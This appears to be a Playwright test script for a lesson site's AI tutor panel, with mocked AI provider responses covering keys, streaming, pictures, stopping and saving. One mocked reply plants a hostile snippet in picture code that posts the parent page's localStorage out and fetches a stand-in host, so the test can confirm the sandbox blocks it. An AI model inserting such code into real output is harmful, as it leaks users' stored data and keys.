// node test/ask.mjs [out dir] [phone|desk]   The Ask panel in a real browser, with the AI companies played by this script: every company, a picture that passes, one that is mended, one that never ends, a bad key, stopping, saving, coming back.
import { createRequire } from 'node:module'; import http from 'node:http'; import fs from 'node:fs'; import assert from 'node:assert/strict';
const { chromium } = createRequire('/mnt/agent/overboard/package.json')('@playwright/test'), site = process.env.SITE ?? new URL('../site', import.meta.url).pathname, [out, only] = process.argv.slice(2);
if (out) fs.mkdirSync(out, { recursive: true });
// Serves the site with the headers the live one has.
const rules = fs.readFileSync(`${site}/_headers`, 'utf8').split(/\n(?=\/)/).map((b) => { const [path, ...l] = b.trim().split('\n'); return [path, l.map((x) => x.trim().split(/:\s(.*)/s).slice(0, 2))]; }), TYPES = { js: 'text/javascript', css: 'text/css', html: 'text/html', json: 'application/json' };
const server = http.createServer((q, r) => { const path = new URL(q.url, 'http://x').pathname, f = site + (path === '/' ? '/index.html' : path); for (const [p, l] of rules) if (p === path || p === '/*') for (const [k, v] of l) r.setHeader(k, v); try { const b = fs.readFileSync(f); r.setHeader('content-type', TYPES[f.split('.').pop()] ?? 'text/plain'); r.end(b); } catch { r.statusCode = 404; r.end(); } }).listen(0);
const home = process.env.URL_LIVE ?? `http://localhost:${server.address().port}/`;

const { SYSTEM, parts } = await import('../site/ask/brief.js'); const GOOD = parts(SYSTEM).code, fence = (c) => `\`\`\`picture\n${c}\n\`\`\``;
const WORDS = 'Take $5 \\cdot 0.3 = 1.5$ first.\n\nThen, on its own line:\n\n$$\\int_0^1 x^2\\,dx = \\frac13$$\n\n- **One** idea\n- `code` and *more*\n\nThat costs 5 dollars.';
const answerTo = (script, ask, body) => { script.asked.push(body);
  if (/draw me|picture/i.test(ask) && /never ends/.test(ask)) return `Here it is.\n\n${fence('while (true) {}')}`; if (/checked|ran that picture/.test(ask)) return fence(GOOD);
  if (/broken/.test(ask)) return `Here it is.\n\n${fence(GOOD.replace('v.z, a)', 'v.nothing, a)'))}`;
  if (/evil/.test(ask)) return `Here.\n\n${fence(GOOD.replace('draw(g, at, v) {', "draw(g, at, v) { try { if (typeof parent !== 'undefined') parent.postMessage({ stole: String(parent.localStorage) }, '*'); } catch (e) {} try { fetch('https://example.com/?x=1').catch(() => {}); } catch (e) {}"))}`;
  if (/wide/.test(ask)) return `Here:\n\n$$a_1x_1 + a_2x_2 + a_3x_3 + a_4x_4 + a_5x_5 + a_6x_6 + a_7x_7 + a_8x_8 + a_9x_9 + a_{10}x_{10} + a_{11}x_{11} + a_{12}x_{12} = b$$\n\n\`\`\`py\nfor i in range(100): print('a line of code that is a good deal wider than any phone', i)\n\`\`\``;
  return /draw/i.test(ask) ? `An arrow turns.\n\n${fence(GOOD)}` : WORDS; };
const sse = (events) => events.map((e) => `${e.type ? `event: ${e.type}\n` : ''}data: ${typeof e === 'string' ? e : JSON.stringify(e)}\n\n`).join(''), pieces = (t) => t.match(/[\s\S]{1,40}/g);
async function play(page, script) {
  const cors = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*' }, json = (r, status, x) => r.fulfill({ status, headers: cors, contentType: 'application/json', body: JSON.stringify(x) });
  await page.route(/api\.anthropic\.com|api\.openai\.com|generativelanguage/, async (r) => {
    const q = r.request(), url = q.url(); if (q.method() === 'OPTIONS') return r.fulfill({ status: 204, headers: cors });
    const auth = `${q.headers()['x-api-key'] ?? ''}${q.headers().authorization ?? ''}`; if (/bad/.test(auth)) return json(r, 401, { type: 'error', error: { type: 'authentication_error', message: 'invalid x-api-key' } });
    if (/models/.test(url)) return json(r, 200, /anthropic/.test(url) ? { data: [{ type: 'model', id: 'claude-opus-5-6', display_name: 'Claude Opus 5.6', created_at: '2026-10-01T00:00:00Z' }, { type: 'model', id: 'claude-sonnet-5-6', display_name: 'Claude Sonnet 5.6', created_at: '2026-10-01T00:00:00Z' }], has_more: false, first_id: 'a', last_id: 'b' } : { object: 'list', data: (/openai\.com/.test(url) ? ['gpt-6.2-sol', 'gpt-6-luna', 'gpt-image-9'] : ['models/gemini-4-hydrogen', 'models/gemini-embedding-9']).map((id) => ({ id, object: 'model', created: 1 })) });
    const body = q.postDataJSON(), list = body.messages ?? body.input, last = list.at(-1).content, ask = (typeof last === 'string' ? last : last[0].text).split('</screen>').pop(); if (/slow/.test(ask)) await new Promise((ok) => setTimeout(ok, 1500));
    const t = answerTo(script, ask, body), send = (events) => r.fulfill({ status: 200, headers: cors, contentType: 'text/event-stream', body: sse(events) }).catch(() => {});
    if (/anthropic/.test(url)) return send([{ type: 'message_start', message: { id: 'm', type: 'message', role: 'assistant', model: body.model, content: [], stop_reason: null, stop_sequence: null, usage: { input_tokens: 1, output_tokens: 1 } } }, { type: 'content_block_start', index: 0, content_block: { type: 'text', text: '' } }, ...pieces(t).map((x) => ({ type: 'content_block_delta', index: 0, delta: { type: 'text_delta', text: x } })), { type: 'content_block_stop', index: 0 }, { type: 'message_delta', delta: { stop_reason: 'end_turn', stop_sequence: null }, usage: { output_tokens: 9 } }, { type: 'message_stop' }]);
    if (/responses/.test(url)) return send([...pieces(t).map((x, i) => ({ type: 'response.output_text.delta', delta: x, item_id: 'i', output_index: 0, content_index: 0, sequence_number: i })), { type: 'response.completed', response: { id: 'r', output: [] }, sequence_number: 999 }]);
    return send([...pieces(t).map((x) => ({ id: 'c', object: 'chat.completion.chunk', choices: [{ index: 0, delta: { content: x } }] })), { id: 'c', object: 'chat.completion.chunk', choices: [{ index: 0, delta: {}, finish_reason: 'stop' }] }, '[DONE]']);
  });
}

const browser = await chromium.launch({ executablePath: '/usr/bin/google-chrome' });
async function run([kind, part]) {
  let errors = [], page = null; try { await go(kind, part, (e, p) => { errors = e; page = p; }); } catch (e) { console.log(kind, part, 'FAILED; the browser said:', errors); if (out) await page?.screenshot({ path: `${out}/${kind}-${part}-failed.png` }).catch(() => {}); throw e; }
}
async function go(kind, part, share) {
  const phone = kind === 'phone', ctx = await browser.newContext({ viewport: phone ? { width: 390, height: 844 } : { width: 1360, height: 820 }, colorScheme: process.env.SCHEME ?? (phone ? 'light' : 'dark'), hasTouch: phone, isMobile: phone }), page = await ctx.newPage(), errors = [], told = [];
  share(errors, page); page.on('pageerror', (e) => errors.push(e.message)); page.on('console', (m) => m.type() === 'error' && !/401|favicon|example\.com/.test(m.text()) && errors.push(m.text())); page.on('request', (r) => /example\.com/.test(r.url()) && told.push(r.url()));
  page.setDefaultTimeout(9000); const script = { asked: [] }; await play(page, script); const shot = async (n) => { if (out) { await page.waitForTimeout(250); await page.screenshot({ path: `${out}/${kind}-${n}.png` }); } };
  const ask = async (t) => { await page.fill('#ask-words', t); await page.keyboard.press('Enter'); }, done = (n) => page.waitForFunction((k) => document.querySelectorAll('.thread:not([hidden]) .answer').length === k && !document.querySelector('.state'), n, { timeout: 45000 }), film = (i = -1) => page.frameLocator('iframe.player').nth(i);
  const steady = async () => { const x = await page.evaluate(() => [document.documentElement.scrollWidth - innerWidth, (() => { const t = document.querySelector('.tutor'), r = t.getBoundingClientRect(); return r.right - innerWidth; })()]); assert.ok(x[0] <= 0 && x[1] <= 1, `sideways ${x}`); };

  const back = '.tutor header .tool:first-child', leave = phone ? back : '.tutor header .wide', menu = async (label) => { await page.click('.tutor [aria-label=More]'); await page.click(`.menu button:has-text("${label}")`); };
  // The learner's own words are at the top of the conversation, and what follows doesn't move them.
  const pinned = async (what) => { await page.waitForTimeout(300); const y = await page.evaluate(() => { const t = document.querySelector('.thread'), y = [...t.querySelectorAll('.you')].at(-1).getBoundingClientRect().top - t.getBoundingClientRect().top; return y; }); assert.ok(Math.abs(y - 20) < 2, `${what}: the question is at ${y}`); };
  // A new picture is all in view, with its words and its controls.
  const whole = async (what) => { await page.waitForTimeout(500); const [above, below] = await page.evaluate(() => { const t = document.querySelector('.thread').getBoundingClientRect(), p = [...document.querySelectorAll('.painted')].at(-1).getBoundingClientRect(); return [p.top - t.top, t.bottom - p.bottom]; }); assert.ok(above >= 0 && below >= 0 && (Math.abs(above - 12) < 2 || (await page.evaluate(() => { const t = document.querySelector('.thread').getBoundingClientRect(), y = [...document.querySelectorAll('.you')].at(-1).getBoundingClientRect(); return y.top >= t.top; }))), `${what}: ${above} above, ${below} below`); };
  async function lesson() {
  await shot('0-closed');
  await page.click('.ask-ai'); await page.waitForSelector('#ask-key'); assert.match(await page.textContent('.why'), /this lesson/); await shot('1-key'); await steady();
  await page.fill('#ask-key', 'who knows'); await page.click('.keyform .go'); assert.equal(await page.locator('.whose button').count(), 3); await shot('2-whose'); assert.equal(script.asked.length, 0);
  await page.fill('#ask-key', 'sk-ant-bad'); await page.click('.keyform .go'); await page.waitForFunction(() => /didn’t accept/.test(document.querySelector('.keyform .bad')?.textContent)); await shot('2-bad-key');
  await page.fill('#ask-key', 'sk-ant-good'); await page.keyboard.press('Enter'); await page.waitForSelector('.below:not([hidden])'); await shot('3-empty');
  assert.equal(await page.locator('.offers.opening button').count(), 3); if (phone) { assert.ok(await page.isVisible('.asked :is(img, canvas)')); assert.equal(await page.locator('.lesson .play button').nth(1).getAttribute('title'), 'Play', 'the lesson waits'); }
  await ask('Why?'); await done(1); assert.equal(await page.locator('.answer li').count(), 2); assert.ok(await page.locator('.answer .katex').count() >= 2); await shot('4-words'); await steady(); await pinned('words');
  { const b = script.asked.at(-1); assert.equal(b.model, 'claude-sonnet-5-6'); assert.match(b.messages.at(-1).content, /^<screen>\nLesson: [\s\S]*<\/screen>\n\nWhy\?$/); }
  await page.click('.offers button:nth-child(3)'); await page.waitForSelector('.making:not([hidden])'); assert.ok((await page.locator('.making').boundingBox()).height > 200); await shot('5-drawing'); await done(2); await film().locator('canvas').waitFor(); await page.waitForTimeout(700); await shot('5-picture'); await steady(); await whole('a picture');
  assert.equal(await film().locator('.hands label').count(), 0); assert.ok((await film().locator('.say[aria-live]').textContent()).length > 20);
  // Its speed: the choices fit in the picture's own box, and the page remembers what was picked.
  await film().locator('.pace').scrollIntoViewIfNeeded(); await film().locator('.pace').click(); await page.waitForTimeout(250); await shot('6-speed');
  { const [x, y, r, b, w, t, all] = await film().locator('.paces').evaluate((e) => { const z = e.getBoundingClientRect(); return [z.left, z.top, z.right, z.bottom, innerWidth, innerHeight, e.scrollHeight <= e.clientHeight]; }); assert.ok(x >= 0 && y >= 0 && r <= w && b <= t && all, `the speeds are cut off: ${[x, y, r, b, w, t]}`); }
  await film().locator('.paces button', { hasText: /^0.5×$/ }).click(); await page.waitForFunction(() => localStorage.getItem('overlearn-pace') === '0.5' && document.querySelector('.lesson .pace').textContent === '0.5×'); assert.equal(await film().locator('.pace').textContent(), '0.5×');
  await film().locator('.pace').click(); await film().locator('.pace').press('Escape').catch(() => {}); await page.waitForTimeout(200); assert.ok(await page.isVisible('.tutor'), 'Escape puts away the speeds, not the chat'); assert.equal(await film().locator('.paces:popover-open').count(), 0);
  if (phone) assert.equal(await film().locator('.grow').isVisible(), false); else { const grow = film().locator('.grow'); await grow.scrollIntoViewIfNeeded(); await page.waitForTimeout(100); await grow.click(); await page.waitForTimeout(200); assert.equal(await page.locator(".painted.big").count(), 1, "enlarges"); await shot('6-big'); await page.keyboard.press('Escape'); assert.equal(await page.locator('.painted.big').count(), 0); }
  await ask('Draw a broken one'); await done(3); assert.match(script.asked.at(-1).messages.at(-1).content, /ran that picture/); await film().locator('canvas').waitFor();
  await ask('Draw an evil one'); await done(4); await film().locator('canvas').waitFor(); await page.waitForTimeout(500); assert.deepEqual(told, [], 'the picture reached the network');
  // Only the last two pictures are told in full.
  await ask('And now?'); await done(5); await pinned('the fifth'); assert.equal(JSON.stringify(script.asked.at(-1).messages).split('```picture').length - 1, 2); assert.match(JSON.stringify(script.asked.at(-1).messages), /An earlier picture stood here/);
  await page.reload(); await page.waitForSelector('.ask-ai'); if (phone) await page.click('.ask-ai'); await done(5); await film().locator('canvas').waitFor(); assert.equal(await film().locator('.play button').nth(1).getAttribute('title'), 'Replay', 'a kept picture rests at its end'); await shot('7-back');
  await shot('7-menu-before'); await page.click('.tutor [aria-label=More]'); await shot('7-menu'); await page.click('.menu button:has-text("Saved")'); assert.equal(await page.locator('.saved li').count(), 3); await page.waitForSelector('.saved img'); await shot('8-saved');
  await page.locator('.saved .tool').nth(1).click(); await page.waitForSelector('.gone'); await shot('8-removed'); await page.click('.gone button'); assert.equal(await page.locator('.saved .row').count(), 3, 'Undo brings it back');
  await page.locator('.saved .row').last().click(); await page.waitForTimeout(500); assert.ok(await page.evaluate(() => { const c = document.querySelector('.painted').getBoundingClientRect(), t = document.querySelector('.thread:not([hidden])').getBoundingClientRect(); return Math.abs(c.top - t.top - 12) < 4; }), 'opens at the picture');
  }
  async function question() {
  // A question: asking first counts for half, a new question starts a new chat, a typed answer survives.
  await connect(0, 'sk-ant-good'); if (phone) { await page.goBack(); await page.waitForFunction(() => document.querySelector('.tutor').hidden); assert.ok(await page.isVisible('.lesson'), 'the phone\'s Back only leaves the chat'); await page.waitForTimeout(100); } await page.evaluate(() => { location.hash = '#practice'; }); await page.waitForSelector('.work .ask-ai'); if (phone || !(await page.isVisible('.tutor'))) await page.click('.ask-ai');
  await page.waitForSelector('.counts:not([hidden])'); assert.equal(await page.locator('.thread .answer').count(), 0); assert.equal(await page.isVisible('.asked'), phone, 'the question is shown where the panel covers it');
  await page.waitForTimeout(350); if (phone) { assert.ok(await page.evaluate(() => { const t = document.querySelector('.tutor').getBoundingClientRect(); return t.top === 0 && Math.abs(t.bottom - innerHeight) < 1; }), 'a whole page'); assert.ok(await page.evaluate(() => { const f = document.querySelector('.work .field .ask, .work .field h1'), a = document.querySelector('.asked'); return !f || a.textContent.includes(f.textContent) || a.textContent.length > 40; }), 'the question itself, not its name'); assert.equal(await page.evaluate(() => document.querySelector('.tutor').getAttribute('role')), 'dialog'); }
  // The question is whole, and part of the conversation: it scrolls away with it and nothing of it stays on top.
  if (phone) { assert.deepEqual(await page.evaluate(() => { const a = document.querySelector('.thread > .asked'); return [a.scrollHeight - a.clientHeight <= 1, document.querySelector('.thread').scrollTop]; }), [true, 0]); assert.equal(await page.getAttribute(back, 'title'), 'Close', 'an arrow takes the chat down'); }
  await shot('9-question'); { const y = await page.evaluate(() => [...document.querySelectorAll('.work .copy .icon')].map((x) => x.getBoundingClientRect().top)); assert.ok(phone || Math.abs(y[0] - y[1]) < 0.6, `icons at ${y}`); }
  if (phone) { await page.setViewportSize({ width: 390, height: 420 }); await page.fill('#ask-words', 'A longer thought\nthat takes\nthree lines'); await shot('9-keyboard'); await steady(); await page.setViewportSize({ width: 390, height: 844 }); }
  await ask('slow one, please'); await page.waitForSelector('.composer [title=Stop]'); await shot('10-waiting'); await page.click('.composer [title=Stop]'); await page.waitForSelector('.thread .trouble'); assert.ok(await page.isHidden('.counts')); await shot('10-stopped');
  // What was never answered makes way for the next question.
  await ask('slow one, again'); await page.waitForSelector('.composer [title=Stop]'); await page.click('.composer [title=Stop]'); await page.waitForSelector('.thread .trouble'); assert.equal(await page.locator('.you').count(), 1); await page.click('.again button'); await done(1); await shot('11-answered'); await steady(); await pinned('answered');
  { const m = script.asked.at(-1).messages; assert.equal(m.length, 1); assert.match(m[0].content, /I haven't answered yet/); }
  if (phone) {
    const above = await page.evaluate(() => document.querySelector('.thread').getBoundingClientRect().top - document.querySelector('.asked').getBoundingClientRect().bottom); assert.ok(above > -1, `the question still shows by ${-above}`);
    await page.click(back); await page.waitForFunction(() => document.querySelector('.tutor').hidden); await page.waitForTimeout(350); assert.ok(await page.isVisible('.work .field'), 'the question is under it'); await shot('11-taken-down'); await page.click('.ask-ai'); await page.waitForTimeout(350); await pinned('opened again');
    await page.evaluate(() => { document.querySelector('.thread').scrollTop = 0; }); await shot('11-scrolled-up'); assert.doesNotMatch(await page.textContent('.asked'), /\[object|undefined/);
  }
  await ask('Something wide'); await done(2); await shot('11-wide'); await steady(); assert.ok(await page.locator('.cut').count() >= 1, 'a cut edge fades');
  }
  async function companies() {
  // The two other companies.
  await connect(1, 'sk-proj-good'); await ask('Draw it'); await done(1); assert.equal(script.asked.at(-1).model, 'gpt-6.2-sol');
  await connect(2, 'AIzaGood'); await ask('Hello'); await done(2); assert.equal(script.asked.at(-1).model, 'gemini-4-hydrogen');
  await menu('AI key'); assert.equal(await page.locator('.keys-kept li').count(), 2); await shot('12-model'); await page.locator('.keys-kept .tool').last().click(); await shot('12-removed'); await page.click('.gone button'); assert.equal(await page.locator('.keys-kept [aria-pressed=true]').textContent(), 'Gemini', 'Undo keeps the one in use'); await page.click(back);
  await ask('Draw a picture that never ends'); await done(3); await shot('12-trouble');
  await page.evaluate(() => { location.hash = '#skills'; }); await page.waitForFunction(() => document.querySelector('.tutor').hidden); await page.locator('.mine-saved').scrollIntoViewIfNeeded(); await shot('13-skills'); await page.click('#key'); await page.waitForSelector('.keys-kept'); assert.equal(await page.getAttribute('#key', 'aria-expanded'), 'true'); await shot('13-key-from-skills'); await page.click(leave); assert.equal(await page.getAttribute('#key', 'aria-expanded'), 'false'); await page.waitForTimeout(100);
  await page.click('.mine-saved'); await page.waitForSelector('.saved img'); await shot('14-saved-from-skills'); await page.locator('.saved .row').first().click(); await film().locator('canvas').waitFor(); await steady(); await shot('15-reopened'); assert.match(await page.textContent('.tutor .name'), /two arrows/);
  // Back from the key leads to the chat it was opened from, and only then to the list.
  await menu('AI key'); if (phone) await page.goBack(); else await page.click(back); await page.waitForFunction(() => /two arrows/.test(document.querySelector('.tutor .name').textContent)); await page.waitForTimeout(100); await page.click(back); await page.waitForSelector('.saved'); await page.click('.spans button:nth-child(2)'); await shot('16-chats'); await page.click(leave); await page.waitForSelector('.tutor', { state: 'hidden' }); await page.waitForTimeout(100);
  // With the last key gone, the page says again what a key is for.
  await page.click('#key'); for (const n of [1, 0]) { await page.locator('.keys-kept .row').first().waitFor(); await page.locator('.keys-kept li:has(.row) .tool').first().click(); assert.equal(await page.locator('.keys-kept .row').count(), n); } assert.ok(await page.isVisible('.why')); assert.equal(await page.locator('.get a').count(), 3); await shot('17-no-key');
  }
  await page.goto(`${home}#lesson-linear-algebra-3`); await page.waitForSelector('.lesson .ask-ai'); const connect = async (n, key) => { if (!(await page.isVisible('.tutor'))) await page.click('.ask-ai'); if (!(await page.isVisible('#ask-key'))) await menu('AI key'); await page.fill('#ask-key', key); await page.click('.keyform .go'); await page.waitForSelector('.below:not([hidden])'); };
  const parts = { lesson, question, companies }; await parts[part](); assert.deepEqual(errors, []); console.log(kind, part, 'passes'); await ctx.close();
}
try { for (const r of await Promise.allSettled(['phone', 'desk'].filter((k) => !only || k === only).flatMap((k) => ['lesson', 'question', 'companies'].map((p) => [k, p])).map(run))) if (r.status === 'rejected') throw r.reason; } catch (e) { console.error(e); process.exitCode = 1; } finally { await browser.close(); server.close(); }
